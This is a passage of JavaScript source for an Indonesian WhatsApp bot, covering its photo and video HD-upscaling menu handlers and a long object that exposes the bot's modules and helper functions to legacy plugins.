              caption: `🎬 VIDEO HD ${result.resolution}p\n\n✅ Video selesai diproses\n🛠️ Metode: ${result.provider}\n✨ Noise dikurangi, detail dan skala ditingkatkan\n\nXeryuu-Md V18 × Sendrich`
            }, { quoted: quoteMessage || m });
          } else {
            return replyV1('❌ Format media tidak dikenal. Balas foto atau video yang didukung.');
          }
        } catch (error) {
          console.error('[HD2 ERROR]', error?.stack || error);
          return replyV1(`❌ Proses HD gagal. ${error?.message || 'Coba lagi dengan file yang lebih kecil atau resolusi lebih rendah.'}`);
        } finally {
          conn.hd2Busy.delete(m.sender);
        }
      };
      const downloadHd2MediaBuffer = async (quotedMedia) => {
        if (!quotedMedia) throw new Error('Pesan media tidak ditemukan.');

        if (typeof quotedMedia.download === 'function') {
          const downloaded = await quotedMedia.download();
          if (Buffer.isBuffer(downloaded) && downloaded.length) return downloaded;
        }
        const content = quotedMedia.msg || quotedMedia.message || quotedMedia;
        let mediaType = quotedMedia.mtype || quotedMedia.type || '';
        if (!mediaType || !content[mediaType]) {
          mediaType = getContentType(content) || '';
        }
        const mediaMessage = content[mediaType] || (/^(image|video|audio|sticker)Message$/.test(mediaType) ? content : null) || content.imageMessage || content.videoMessage;
        if (!mediaMessage) throw new Error('Isi pesan bukan media yang bisa diunduh.');
        const stream = await downloadContentFromMessage(mediaMessage, mediaType.replace(/Message$/, '').toLowerCase());
        const chunks = [];
        for await (const chunk of stream) chunks.push(Buffer.from(chunk));
        const buffer = Buffer.concat(chunks);
        if (!buffer.length) throw new Error('Media gagal diunduh dari pesan.');
        return buffer;
      };

      const cacheHd2MediaAndShowButtons = async (quotedMedia, mime) => {
        conn.hd2Pending = conn.hd2Pending || new Map();
        conn.hd2Preparing = conn.hd2Preparing || new Set();
        const key = getHd2SessionKey();
        if (conn.hd2Preparing.has(key)) return replyV1('⏳ Media kamu sedang disiapkan. Tunggu sebentar, ya.');
        conn.hd2Preparing.add(key);
        try {
          const buffer = await downloadHd2MediaBuffer(quotedMedia);
          if (!Buffer.isBuffer(buffer) || !buffer.length) throw new Error('Media gagal diunduh dari pesan.');
          const limit = /^image\//.test(mime) ? 18 * 1024 * 1024 : 42 * 1024 * 1024;
          if (buffer.length > limit) throw new Error(/^image\//.test(mime) ? 'Foto maksimal 18 MB.' : 'Video maksimal 42 MB.');
          const pending = conn.hd2Pending;
          pruneHd2Pending(pending);
          pending.delete(key);

          const sizeOfPending = () => [...pending.values()].reduce((sum, entry) => sum + (entry.buffer?.length || 0), 0);
          while (pending.size >= HD2_PENDING_MAX_COUNT || sizeOfPending() + buffer.length > HD2_PENDING_MAX_BYTES) {
            const oldestKey = pending.keys().next().value;
            if (!oldestKey) break;
            pending.delete(oldestKey);
          }
          if (buffer.length > HD2_PENDING_MAX_BYTES) throw new Error('Media terlalu besar untuk menu pilihan HD.');
          pending.set(key, { buffer, mime, expiresAt: Date.now() + HD2_PENDING_TTL });
          const isImage = /^image\//.test(mime);
          const videoButtons = [
            { title: '📱 720p', id: `${prefix}hd2select 720p` },
            { title: '🎬 1080p', id: `${prefix}hd2select 1080p` },
            { title: '💠 2K', id: `${prefix}hd2select 2k` },
            { title: '💎 4K', id: `${prefix}hd2select 4k` }
          ];
          const menuText = isImage
            ? '✨ PILIH KUALITAS FOTO\n\nPilih tingkat peningkatan yang kamu inginkan.\nHasil dikirim sebagai dokumen agar kualitas tidak turun.\n\n✨ Foto 2x — seimbang untuk dibagikan\n💎 Foto 4x — resolusi lebih besar (maks 4096px)\n\n⏳ Pilihan berlaku selama 3 menit.'
            : '🎬 PILIH RESOLUSI VIDEO\n\nPilih resolusi hasil yang kamu inginkan.\nPemrosesan resolusi tinggi membutuhkan waktu lebih lama.\n\n📱 720p — lebih ringan\n🎬 1080p — Full HD\n💠 2K — detail lebih tinggi\n💎 4K — ukuran file lebih besar\n\n⏳ Pilihan berlaku selama 3 menit.';
          const fallbackText = `${menuText}\n\nTombol tidak muncul? Ketik ${prefix}hd2select lalu pilih: ${isImage ? '2x atau 4x' : '720p, 1080p, 2k, atau 4k'} (dalam 3 menit).`;
          if (isImage) {
            return sendWaListMenu({
              text: menuText,
              title: 'Pilih Kualitas HD',
              footer: 'Peningkatan kualitas foto',
              sections: [{
                title: 'Kualitas foto',
                rows: [
                  { title: '✨ Foto 2x', description: 'Seimbang, cocok untuk dibagikan', id: `${prefix}hd2select 2x` },
                  { title: '💎 Foto 4x', description: 'Resolusi lebih besar (maks 4096px)', id: `${prefix}hd2select 4x` }
                ]
              }],
              fallbackText
            });
          }
          return sendWaQuickReplyMenu({
            text: menuText,
            footer: 'Peningkatan kualitas video',
            buttons: videoButtons,
            fallbackText
          });
        } finally {
          conn.hd2Preparing.delete(key);
        }
      };

      try {
        const handledXeryuuAnswer = await xeryuuExtension.processAnswer({
          conn,
          m,
          body,
          isCmd,
          economy,
          reply: replyV1,
          saveGlobalDb: () => saveDB(global.db)
        });
        if (handledXeryuuAnswer) return;
      } catch (error) {
        console.error('[XERYUU GAME ANSWER]', error?.stack || error);
      }
      const xeryuuLegacyPluginEnvironment = Object.create(null);
      Object.defineProperties(xeryuuLegacyPluginEnvironment, {
        "settingsModule": { enumerable: true, get: () => settingsModule },
        "fsModule": { enumerable: true, get: () => fsModule },
        "pathModule": { enumerable: true, get: () => pathModule },
        "persistentGroupSettingsModule": { enumerable: true, get: () => persistentGroupSettingsModule },
        "scheduledBroadcastModule": { enumerable: true, get: () => scheduledBroadcastModule },
        "utilModule": { enumerable: true, get: () => utilModule },
        "jimpModule": { enumerable: true, get: () => jimpModule },
        "axiosModule": { enumerable: true, get: () => axiosModule },
        "authenModule": { enumerable: true, get: () => authenModule },
        "chalkModule": { enumerable: true, get: () => chalkModule },
        "ytSearchModule": { enumerable: true, get: () => ytSearchModule },
        "youtubeScraperModule": { enumerable: true, get: () => youtubeScraperModule },
        "musicDownloaderModule2": { enumerable: true, get: () => musicDownloaderModule2 },
        "scraprDownloaderModule": { enumerable: true, get: () => scraprDownloaderModule },
        "ruhendScraperModule": { enumerable: true, get: () => ruhendScraperModule },
        "jsConfuserModule": { enumerable: true, get: () => jsConfuserModule },
        "performanceNowModule": { enumerable: true, get: () => performanceNowModule },
        "momentTimezoneModule": { enumerable: true, get: () => momentTimezoneModule },
        "nodeOsUtilsModule": { enumerable: true, get: () => nodeOsUtilsModule },
        "cheerioModule": { enumerable: true, get: () => cheerioModule },
        "osModule": { enumerable: true, get: () => osModule },
        "cfontsModule": { enumerable: true, get: () => cfontsModule },
        "pinoModule": { enumerable: true, get: () => pinoModule },
        "ssh2Module": { enumerable: true, get: () => ssh2Module },
        "nodeFetchModule": { enumerable: true, get: () => nodeFetchModule },
        "cryptoModule": { enumerable: true, get: () => cryptoModule },
        "afkModule": { enumerable: true, get: () => afkModule },
        "ampremModule": { enumerable: true, get: () => ampremModule },
        "uploadenModule": { enumerable: true, get: () => uploadenModule },
        "githubUpdateUserModule": { enumerable: true, get: () => githubUpdateUserModule },
        "vmModule": { enumerable: true, get: () => vmModule },
        "childProcessModule": { enumerable: true, get: () => childProcessModule },
        "baileysModule": { enumerable: true, get: () => baileysModule },
        "antipromosiModule": { enumerable: true, get: () => antipromosiModule },
        "antivirtexModule": { enumerable: true, get: () => antivirtexModule },
        "antibotModule": { enumerable: true, get: () => antibotModule },
        "lumaModule": { enumerable: true, get: () => lumaModule },
        "rwmModule": { enumerable: true, get: () => rwmModule },
        "userBanModule": { enumerable: true, get: () => userBanModule },
        "scrapePrimbonModule": { enumerable: true, get: () => scrapePrimbonModule },
        "scraperModule": { enumerable: true, get: () => scraperModule },
        "pinterestCarouselModule": { enumerable: true, get: () => pinterestCarouselModule },
        "paymentCarouselModule": { enumerable: true, get: () => paymentCarouselModule },
        "transactionQrDeliveryModule": { enumerable: true, get: () => transactionQrDeliveryModule },
        "transactionQrInteractiveModule": { enumerable: true, get: () => transactionQrInteractiveModule },
        "rpgFunIntegrationModule": { enumerable: true, get: () => rpgFunIntegrationModule },
        "converterModule": { enumerable: true, get: () => converterModule },
        "uploaderModule": { enumerable: true, get: () => uploaderModule },
        "functionModule": { enumerable: true, get: () => functionModule },
        "dhnApiModule": { enumerable: true, get: () => dhnApiModule },
        "upchModule": { enumerable: true, get: () => upchModule },
        "xeryuuFeaturesModule": { enumerable: true, get: () => xeryuuFeaturesModule },
        "gamesModule": { enumerable: true, get: () => gamesModule },
        "xeryuuExtensionModule": { enumerable: true, get: () => xeryuuExtensionModule },
        "tourlModule": { enumerable: true, get: () => tourlModule },
        "bratModule": { enumerable: true, get: () => bratModule },
        "indonesiaToolsModule": { enumerable: true, get: () => indonesiaToolsModule },
        "xeryuuExtrasModule": { enumerable: true, get: () => xeryuuExtrasModule },
        "caklontongModule": { enumerable: true, get: () => caklontongModule },
        "richhtmlModule": { enumerable: true, get: () => richhtmlModule },
        "richmediaModule": { enumerable: true, get: () => richmediaModule },
        "richspotifyModule": { enumerable: true, get: () => richspotifyModule },
        "storyeditModule": { enumerable: true, get: () => storyeditModule },
        "funmenuModule": { enumerable: true, get: () => funmenuModule },
        "hdModule": { enumerable: true, get: () => hdModule },
        "richstalkModule": { enumerable: true, get: () => richstalkModule },
        "judiModule": { enumerable: true, get: () => judiModule },
        "economyModule": { enumerable: true, get: () => economyModule },
        "telegramModule": { enumerable: true, get: () => telegramModule },
        "topupModule": { enumerable: true, get: () => topupModule },
        "nokosModule": { enumerable: true, get: () => nokosModule },
        "depositModule": { enumerable: true, get: () => depositModule },
        "convertPulsaModule": { enumerable: true, get: () => convertPulsaModule },
        "purchasePaymentModule": { enumerable: true, get: () => purchasePaymentModule },
        "storeModule": { enumerable: true, get: () => storeModule },
        "jadibotModule": { enumerable: true, get: () => jadibotModule },
        "sewaModule": { enumerable: true, get: () => sewaModule },
        "antikudetaModule": { enumerable: true, get: () => antikudetaModule },
        "listModule": { enumerable: true, get: () => listModule },
        "fileTypeModule": { enumerable: true, get: () => fileTypeModule },
        "canvasModule": { enumerable: true, get: () => canvasModule },
        "fsPromisesModule": { enumerable: true, get: () => fsPromisesModule },
        "formDataModule": { enumerable: true, get: () => formDataModule },
        "werewolfModule": { enumerable: true, get: () => werewolfModule },
        "sharpModule": { enumerable: true, get: () => sharpModule },
        "mimeTypesModule": { enumerable: true, get: () => mimeTypesModule },
        "antideleteModule": { enumerable: true, get: () => antideleteModule },
        "unzipperModule": { enumerable: true, get: () => unzipperModule },
        "createRequire": { enumerable: true, get: () => createRequire },
        "fileURLToPath": { enumerable: true, get: () => fileURLToPath },
        "dirname": { enumerable: true, get: () => dirname },
        "resolve": { enumerable: true, get: () => resolve },
        "__filename": { enumerable: true, get: () => __filename },
        "__dirname": { enumerable: true, get: () => __dirname },
        "require": { enumerable: true, get: () => require },
        "fs": { enumerable: true, get: () => fs },
        "path": { enumerable: true, get: () => path },
        "projectPath": { enumerable: true, get: () => projectPath },
        "persistentGroupSettings": { enumerable: true, get: () => persistentGroupSettings },
        "scheduledBroadcastService": { enumerable: true, get: () => scheduledBroadcastService },
        "reportedProjectReadErrors": { enumerable: true, get: () => reportedProjectReadErrors },
        "projectAssetCache": { enumerable: true, get: () => projectAssetCache },
        "readProjectJson": { enumerable: true, get: () => readProjectJson },
        "readProjectAsset": { enumerable: true, get: () => readProjectAsset },
        "DB_FILE": { enumerable: true, get: () => DB_FILE },
        "util": { enumerable: true, get: () => util },
        "jimp": { enumerable: true, get: () => jimp },
        "axios": { enumerable: true, get: () => axios },
        "xeryuuLocalAuth": { enumerable: true, get: () => xeryuuLocalAuth, set: value => { xeryuuLocalAuth = value; } },
        "xeryuuPrivateApiKeys": { enumerable: true, get: () => xeryuuPrivateApiKeys },
        "getXeryuuPrivateKey": { enumerable: true, get: () => getXeryuuPrivateKey },
        "chalk": { enumerable: true, get: () => chalk },
        "yts": { enumerable: true, get: () => yts },
        "ytdl": { enumerable: true, get: () => ytdl },
        "downloadYouTubeAudio": { enumerable: true, get: () => downloadYouTubeAudio },
        "downloadYouTubeVideo": { enumerable: true, get: () => downloadYouTubeVideo },
        "normalizeYouTubeUrl": { enumerable: true, get: () => normalizeYouTubeUrl },
        "searchYouTubeMusic": { enumerable: true, get: () => searchYouTubeMusic },
        "searchSpotifyTracks": { enumerable: true, get: () => searchSpotifyTracks },
        "validSpotifyTrackUrl": { enumerable: true, get: () => validSpotifyTrackUrl },
        "downloadSpotifyAudio": { enumerable: true, get: () => downloadSpotifyAudio },
        "resolveScraprPlatform": { enumerable: true, get: () => resolveScraprPlatform },
        "extractScrapr": { enumerable: true, get: () => extractScrapr },
        "sendScraprToWhatsApp": { enumerable: true, get: () => sendScraprToWhatsApp },
        "normalizeInstagramPostUrl": { enumerable: true, get: () => normalizeInstagramPostUrl },
        "ytmp3": { enumerable: true, get: () => ytmp3 },
        "ytmp4": { enumerable: true, get: () => ytmp4 },
        "JsConfuser": { enumerable: true, get: () => JsConfuser },
        "speed": { enumerable: true, get: () => speed },
        "moment": { enumerable: true, get: () => moment },
        "nou": { enumerable: true, get: () => nou },
        "cheerio": { enumerable: true, get: () => cheerio },
        "os": { enumerable: true, get: () => os },
        "say": { enumerable: true, get: () => say },
        "pino": { enumerable: true, get: () => pino },
        "Client": { enumerable: true, get: () => Client },
        "fetch": { enumerable: true, get: () => fetch },
        "crypto": { enumerable: true, get: () => crypto },
        "TIKTOK_DOWNLOAD_SELECTIONS": { enumerable: true, get: () => TIKTOK_DOWNLOAD_SELECTIONS },
        "TIKTOK_DOWNLOAD_SELECTION_TTL": { enumerable: true, get: () => TIKTOK_DOWNLOAD_SELECTION_TTL },
        "TIKTOK_DOWNLOAD_SELECTION_MAX": { enumerable: true, get: () => TIKTOK_DOWNLOAD_SELECTION_MAX },
        "pruneTikTokDownloadSelections": { enumerable: true, get: () => pruneTikTokDownloadSelections },
        "createTikTokDownloadSelection": { enumerable: true, get: () => createTikTokDownloadSelection },
        "getTikTokDownloadSelection": { enumerable: true, get: () => getTikTokDownloadSelection },
        "afk": { enumerable: true, get: () => afk, set: value => { afk = value; } },
        "_afk": { enumerable: true, get: () => afkList, set: value => { afkList = value; } },
        "ampremium": { enumerable: true, get: () => ampremium },
        "uploaden": { enumerable: true, get: () => uploaden },
        "githubUpdateUser": { enumerable: true, get: () => githubUpdateUser },
        "vm": { enumerable: true, get: () => vm },
        "exec": { enumerable: true, get: () => exec },
        "spawn": { enumerable: true, get: () => spawn },
        "execSync": { enumerable: true, get: () => execSync },
        "totalfitur": { enumerable: true, get: () => totalfitur },
        "WAConnection": { enumerable: true, get: () => WAConnection },
        "BufferJSON": { enumerable: true, get: () => BufferJSON },
        "WA_DEFAULT_EPHEMERAL": { enumerable: true, get: () => WA_DEFAULT_EPHEMERAL },
        "generateWAMessageFromContent": { enumerable: true, get: () => generateWAMessageFromContent },
        "proto": { enumerable: true, get: () => proto },
        "getBinaryNodeChildren": { enumerable: true, get: () => getBinaryNodeChildren },
        "useMultiFileAuthState": { enumerable: true, get: () => useMultiFileAuthState },
        "generateWAMessageContent": { enumerable: true, get: () => generateWAMessageContent },
        "downloadContentFromMessage": { enumerable: true, get: () => downloadContentFromMessage },
        "generateWAMessage": { enumerable: true, get: () => generateWAMessage },
        "prepareWAMessageMedia": { enumerable: true, get: () => prepareWAMessageMedia },
        "areJidsSameUser": { enumerable: true, get: () => areJidsSameUser },
        "getContentType": { enumerable: true, get: () => getContentType },
        "handleAntiPromosi": { enumerable: true, get: () => handleAntiPromosi },
        "clearGroupChallenges": { enumerable: true, get: () => clearGroupChallenges },
        "analyzeVirtex": { enumerable: true, get: () => analyzeVirtex },
        "antiBotService": { enumerable: true, get: () => antiBotService },
        "Luma": { enumerable: true, get: () => Luma },
        "ezremove": { enumerable: true, get: () => ezremove },
        "isBannedUser": { enumerable: true, get: () => isBannedUser },
        "bannedFile": { enumerable: true, get: () => bannedFile },
        "Primbon": { enumerable: true, get: () => Primbon },
        "primbon": { enumerable: true, get: () => primbon },
        "contactsData": { enumerable: true, get: () => contactsData },
        "ownersData": { enumerable: true, get: () => ownersData },
        "premiumData": { enumerable: true, get: () => premiumData },
        "listData": { enumerable: true, get: () => listData },
        "contacts": { enumerable: true, get: () => contacts },
        "owners": { enumerable: true, get: () => owners },
        "premium": { enumerable: true, get: () => premium },
        "list": { enumerable: true, get: () => list },
        "pinterest": { enumerable: true, get: () => pinterest },
        "pinterest2": { enumerable: true, get: () => pinterest2 },
        "pinterestSearch": { enumerable: true, get: () => pinterestSearch },
        "remini": { enumerable: true, get: () => remini },
        "mediafire": { enumerable: true, get: () => mediafire },
        "tiktokDl": { enumerable: true, get: () => tiktokDl },
        "ephoto": { enumerable: true, get: () => ephoto },
        "createPinterestCarouselSender": { enumerable: true, get: () => createPinterestCarouselSender },
        "sendPinterestSearchFallback": { enumerable: true, get: () => sendPinterestSearchFallback },
        "createPaymentCarouselSender": { enumerable: true, get: () => createPaymentCarouselSender },
        "sendQrImageMessage": { enumerable: true, get: () => sendQrImageMessage },
        "sendQrWithButtonsInteractive": { enumerable: true, get: () => sendQrWithButtonsInteractive },
        "xeryuuRpgFunIntegration": { enumerable: true, get: () => xeryuuRpgFunIntegration },
        "sendXeryuuPaymentCarousel": { enumerable: true, get: () => sendXeryuuPaymentCarousel },
        "toAudio": { enumerable: true, get: () => toAudio },
        "toPTT": { enumerable: true, get: () => toPTT },
        "toVideo": { enumerable: true, get: () => toVideo },
        "ffmpeg": { enumerable: true, get: () => ffmpeg },
        "CatBox": { enumerable: true, get: () => CatBox },
        "TelegraPh": { enumerable: true, get: () => TelegraPh },
        "floNime": { enumerable: true, get: () => floNime },
        "uptotelegra": { enumerable: true, get: () => uptotelegra },
        "getDevice": { enumerable: true, get: () => getDevice },
        "unixTimestampSeconds": { enumerable: true, get: () => unixTimestampSeconds },
        "generateMessageTag": { enumerable: true, get: () => generateMessageTag },
        "processTime": { enumerable: true, get: () => processTime },
        "webApi": { enumerable: true, get: () => webApi },
        "getRandom": { enumerable: true, get: () => getRandom },
        "getBuffer": { enumerable: true, get: () => getBuffer },
        "fetchJson": { enumerable: true, get: () => fetchJson },
        "runtime": { enumerable: true, get: () => runtime },
        "clockString": { enumerable: true, get: () => clockString },
        "sleep": { enumerable: true, get: () => sleep },
        "isUrl": { enumerable: true, get: () => isUrl },
        "getTime": { enumerable: true, get: () => getTime },
        "formatDate": { enumerable: true, get: () => formatDate },
        "tanggal": { enumerable: true, get: () => tanggal },
        "formatp": { enumerable: true, get: () => formatp },
        "jsonformat": { enumerable: true, get: () => jsonformat },
        "reSize": { enumerable: true, get: () => reSize },
        "toHD": { enumerable: true, get: () => toHD },
        "logic": { enumerable: true, get: () => logic },
        "generateProfilePicture": { enumerable: true, get: () => generateProfilePicture },
        "bytesToSize": { enumerable: true, get: () => bytesToSize },
        "checkBandwidth": { enumerable: true, get: () => checkBandwidth },
        "getSizeMedia": { enumerable: true, get: () => getSizeMedia },
        "parseMention": { enumerable: true, get: () => parseMention },
        "getGroupAdmins": { enumerable: true, get: () => getGroupAdmins },
        "readFileTxt": { enumerable: true, get: () => readFileTxt },
        "readFileJson": { enumerable: true, get: () => readFileJson },
        "getHashedPassword": { enumerable: true, get: () => getHashedPassword },
        "generateAuthToken": { enumerable: true, get: () => generateAuthToken },
        "cekMenfes": { enumerable: true, get: () => cekMenfes },
        "generateToken": { enumerable: true, get: () => generateToken },
        "batasiTeks": { enumerable: true, get: () => batasiTeks },
        "randomText": { enumerable: true, get: () => randomText },
        "isEmoji": { enumerable: true, get: () => isEmoji },
        "getTypeUrlMedia": { enumerable: true, get: () => getTypeUrlMedia },
        "pickRandom": { enumerable: true, get: () => pickRandom },
        "toIDR": { enumerable: true, get: () => toIDR },
        "capital": { enumerable: true, get: () => capital },
        "FajarNews": { enumerable: true, get: () => FajarNews },
        "BBCNews": { enumerable: true, get: () => BBCNews },
        "metroNews": { enumerable: true, get: () => metroNews },
        "CNNNews": { enumerable: true, get: () => CNNNews },
        "iNews": { enumerable: true, get: () => iNews },
        "KumparanNews": { enumerable: true, get: () => KumparanNews },
        "TribunNews": { enumerable: true, get: () => TribunNews },
        "DailyNews": { enumerable: true, get: () => DailyNews },
        "DetikNews": { enumerable: true, get: () => DetikNews },
        "OkezoneNews": { enumerable: true, get: () => OkezoneNews },
        "CNBCNews": { enumerable: true, get: () => CNBCNews },
        "KompasNews": { enumerable: true, get: () => KompasNews },
        "SindoNews": { enumerable: true, get: () => SindoNews },
        "TempoNews": { enumerable: true, get: () => TempoNews },
        "IndozoneNews": { enumerable: true, get: () => IndozoneNews },
        "AntaraNews": { enumerable: true, get: () => AntaraNews },
        "RepublikaNews": { enumerable: true, get: () => RepublikaNews },
        "VivaNews": { enumerable: true, get: () => VivaNews },
        "KontanNews": { enumerable: true, get: () => KontanNews },
        "MerdekaNews": { enumerable: true, get: () => MerdekaNews },
        "KomikuSearch": { enumerable: true, get: () => KomikuSearch },
        "AniPlanetSearch": { enumerable: true, get: () => AniPlanetSearch },
        "KomikFoxSearch": { enumerable: true, get: () => KomikFoxSearch },
        "KomikStationSearch": { enumerable: true, get: () => KomikStationSearch },
        "MangakuSearch": { enumerable: true, get: () => MangakuSearch },
        "KiryuuSearch": { enumerable: true, get: () => KiryuuSearch },
        "KissMangaSearch": { enumerable: true, get: () => KissMangaSearch },
        "KlikMangaSearch": { enumerable: true, get: () => KlikMangaSearch },
        "PalingMurah": { enumerable: true, get: () => PalingMurah },
        "LayarKaca21": { enumerable: true, get: () => LayarKaca21 },
        "AminoApps": { enumerable: true, get: () => AminoApps },
        "Mangatoon": { enumerable: true, get: () => Mangatoon },
        "WAModsSearch": { enumerable: true, get: () => WAModsSearch },
        "Emojis": { enumerable: true, get: () => Emojis },
        "CoronaInfo": { enumerable: true, get: () => CoronaInfo },
        "JalanTikusMeme": { enumerable: true, get: () => JalanTikusMeme },
        "Cerpen": { enumerable: true, get: () => Cerpen },
        "Quotes": { enumerable: true, get: () => Quotes },
        "Couples": { enumerable: true, get: () => Couples },
        "Darkjokes": { enumerable: true, get: () => Darkjokes },
        "targetChannelData": { enumerable: true, get: () => targetChannelData },
        "loadTargetChannel": { enumerable: true, get: () => loadTargetChannel },
        "saveTargetChannel": { enumerable: true, get: () => saveTargetChannel },
        "UploadFileUgu": { enumerable: true, get: () => UploadFileUgu },
        "xeryuuV18Features": { enumerable: true, get: () => xeryuuV18Features },
        "gameHub": { enumerable: true, get: () => gameHub },
        "xeryuuExtension": { enumerable: true, get: () => xeryuuExtension },
        "tourlService": { enumerable: true, get: () => tourlService },
        "bratService": { enumerable: true, get: () => bratService },
        "indonesiaTools": { enumerable: true, get: () => indonesiaTools },
        "xeryuuExtras": { enumerable: true, get: () => xeryuuExtras },
        "caklontongService": { enumerable: true, get: () => caklontongService },
        "sendRichHtmlGame": { enumerable: true, get: () => sendRichHtmlGame },
        "listRichHtmlGames": { enumerable: true, get: () => listRichHtmlGames },
        "sendRichYoutube": { enumerable: true, get: () => sendRichYoutube },
        "sendRichTourl": { enumerable: true, get: () => sendRichTourl },
        "searchYouTube": { enumerable: true, get: () => searchYouTube },
        "resolveYouTubeAudio": { enumerable: true, get: () => resolveYouTubeAudio },
        "publicApiBase": { enumerable: true, get: () => publicApiBase },
        "sendRichSpotify": { enumerable: true, get: () => sendRichSpotify },
        "storyEditService": { enumerable: true, get: () => storyEditService },
        "funMenu": { enumerable: true, get: () => funMenu },
        "xeryuuPluginLoaderPromise": { enumerable: true, get: () => xeryuuPluginLoaderPromise },
        "FUN_MENU_REPLY_COMMANDS": { enumerable: true, get: () => FUN_MENU_REPLY_COMMANDS },
        "hdService": { enumerable: true, get: () => hdService },
        "sendRichStalk": { enumerable: true, get: () => sendRichStalk },
        "formatStalkError": { enumerable: true, get: () => formatStalkError },
        "judi": { enumerable: true, get: () => judi },
        "economy": { enumerable: true, get: () => economy },
        "telegramService": { enumerable: true, get: () => telegramService },
        "topupService": { enumerable: true, get: () => topupService },
        "nokosService": { enumerable: true, get: () => nokosService },
        "depositService": { enumerable: true, get: () => depositService },
        "convertPulsaService": { enumerable: true, get: () => convertPulsaService },
        "purchasePayment": { enumerable: true, get: () => purchasePayment },
        "storeService": { enumerable: true, get: () => storeService },
        "jadibotService": { enumerable: true, get: () => jadibotService },
        "sewaService": { enumerable: true, get: () => sewaService },
        "antiKudetaService": { enumerable: true, get: () => antiKudetaService },
        "convertPulsaActiveConn": { enumerable: true, get: () => convertPulsaActiveConn, set: value => { convertPulsaActiveConn = value; } },
        "convertPulsaStatusLabel": { enumerable: true, get: () => convertPulsaStatusLabel },
        "monospace": { enumerable: true, get: () => monospace },
        "getXeryuuContactNameSafe": { enumerable: true, get: () => getXeryuuContactNameSafe },
        "anonymousQueue": { enumerable: true, get: () => anonymousQueue },
        "anonymousSessions": { enumerable: true, get: () => anonymousSessions },
        "groupGameState": { enumerable: true, get: () => groupGameState },
        "QUIZ_LIST": { enumerable: true, get: () => QUIZ_LIST },
        "TRIVIA_LIST": { enumerable: true, get: () => TRIVIA_LIST },
        "SONG_LIST": { enumerable: true, get: () => SONG_LIST },
        "normalizeGameAnswer": { enumerable: true, get: () => normalizeGameAnswer },
        "randomItem": { enumerable: true, get: () => randomItem },
        "gameKey": { enumerable: true, get: () => gameKey },
        "removeFromAnonymousQueue": { enumerable: true, get: () => removeFromAnonymousQueue },
        "randomNomor": { enumerable: true, get: () => randomNomor },
        "gamewaktu": { enumerable: true, get: () => gamewaktu },
        "xnalzMemory": { enumerable: true, get: () => xnalzMemory, set: value => { xnalzMemory = value; } },
        "onlygc": { enumerable: true, get: () => onlygc, set: value => { onlygc = value; } },
        "xnalzAuto": { enumerable: true, get: () => xnalzAuto, set: value => { xnalzAuto = value; } },
        "autoRes": { enumerable: true, get: () => autoRes, set: value => { autoRes = value; } },
        "DEFAULT_USER_LIMIT": { enumerable: true, get: () => DEFAULT_USER_LIMIT },
        "startAnonymous": { enumerable: true, get: () => startAnonymous },
        "stopAnonymous": { enumerable: true, get: () => stopAnonymous },
        "xeryuuCommandQueue": { enumerable: true, get: () => xeryuuCommandQueue },
        "xeryuuQueueNoticeAt": { enumerable: true, get: () => xeryuuQueueNoticeAt },
        "xeryuuCommandQueueRunning": { enumerable: true, get: () => xeryuuCommandQueueRunning, set: value => { xeryuuCommandQueueRunning = value; } },
        "xeryuuQueueLastCleanupAt": { enumerable: true, get: () => xeryuuQueueLastCleanupAt, set: value => { xeryuuQueueLastCleanupAt = value; } },
        "XERYUU_MAX_PENDING_COMMANDS": { enumerable: true, get: () => XERYUU_MAX_PENDING_COMMANDS },
        "XERYUU_QUEUE_NOTICE_INTERVAL_MS": { enumerable: true, get: () => XERYUU_QUEUE_NOTICE_INTERVAL_MS },
        "XERYUU_BROADCAST_QUEUE_BYPASS_COMMANDS": { enumerable: true, get: () => XERYUU_BROADCAST_QUEUE_BYPASS_COMMANDS },
        "isXeryuuBroadcastSocketReady": { enumerable: true, get: () => isXeryuuBroadcastSocketReady },
        "isXeryuuBroadcastConnectionError": { enumerable: true, get: () => isXeryuuBroadcastConnectionError },
        "isXeryuuBroadcastRateLimitError": { enumerable: true, get: () => isXeryuuBroadcastRateLimitError },
        "XERYUU_BROADCAST_RATE_LIMIT_BACKOFF_MS": { enumerable: true, get: () => XERYUU_BROADCAST_RATE_LIMIT_BACKOFF_MS },
        "xeryuuBroadcastRateLimitBackoffMs": { enumerable: true, get: () => xeryuuBroadcastRateLimitBackoffMs },
        "waitXeryuuBroadcastDelay": { enumerable: true, get: () => waitXeryuuBroadcastDelay },
        "waitForXeryuuBroadcastSocket": { enumerable: true, get: () => waitForXeryuuBroadcastSocket },
        "fetchXeryuuBroadcastGroups": { enumerable: true, get: () => fetchXeryuuBroadcastGroups },
        "drainXeryuuCommandQueue": { enumerable: true, get: () => drainXeryuuCommandQueue },
        "addCommandToQueue": { enumerable: true, get: () => addCommandToQueue },
        "getXeryuuCommandQueueStats": { enumerable: true, get: () => getXeryuuCommandQueueStats },
        "xeryuuCommandQueueCore": { enumerable: true, get: () => xeryuuCommandQueueCore },
        "safeSend": { enumerable: true, get: () => safeSend },
        "isMenuOrFormattedXeryuuReply": { enumerable: true, get: () => isMenuOrFormattedXeryuuReply },
        "isXeryuuMenuText": { enumerable: true, get: () => isXeryuuMenuText },
        "styleXeryuuReplyText": { enumerable: true, get: () => styleXeryuuReplyText },
        "sendPinterestCarousel": { enumerable: true, get: () => sendPinterestCarousel },
        "applyQuoteContextToRelayPayload": { enumerable: true, get: () => applyQuoteContextToRelayPayload },
        "normalizeOutboundMentionPayload": { enumerable: true, get: () => normalizeOutboundMentionPayload },
        "containsInteractivePayload": { enumerable: true, get: () => containsInteractivePayload },
        "withDefaultQuotedReplies": { enumerable: true, get: () => withDefaultQuotedReplies },
        "SEWA_FILE": { enumerable: true, get: () => SEWA_FILE },
        "loadSewaData": { enumerable: true, get: () => loadSewaData },
        "saveSewaData": { enumerable: true, get: () => saveSewaData },
        "sendRichGameMenu": { enumerable: true, get: () => sendRichGameMenu },
        "richGameMenuFallback": { enumerable: true, get: () => richGameMenuFallback },
        "sendPurchaseMethodMenu": { enumerable: true, get: () => sendPurchaseMethodMenu },
        "sendPurchaseQr": { enumerable: true, get: () => sendPurchaseQr },
        "notifyWaPurchaseOwner": { enumerable: true, get: () => notifyWaPurchaseOwner },
        "handleWaPurchaseBalance": { enumerable: true, get: () => handleWaPurchaseBalance },
        "HD2_PENDING_TTL": { enumerable: true, get: () => HD2_PENDING_TTL },
        "HD2_PENDING_MAX_COUNT": { enumerable: true, get: () => HD2_PENDING_MAX_COUNT },
        "HD2_PENDING_MAX_BYTES": { enumerable: true, get: () => HD2_PENDING_MAX_BYTES },
        "getHd2SessionKey": { enumerable: true, get: () => getHd2SessionKey },
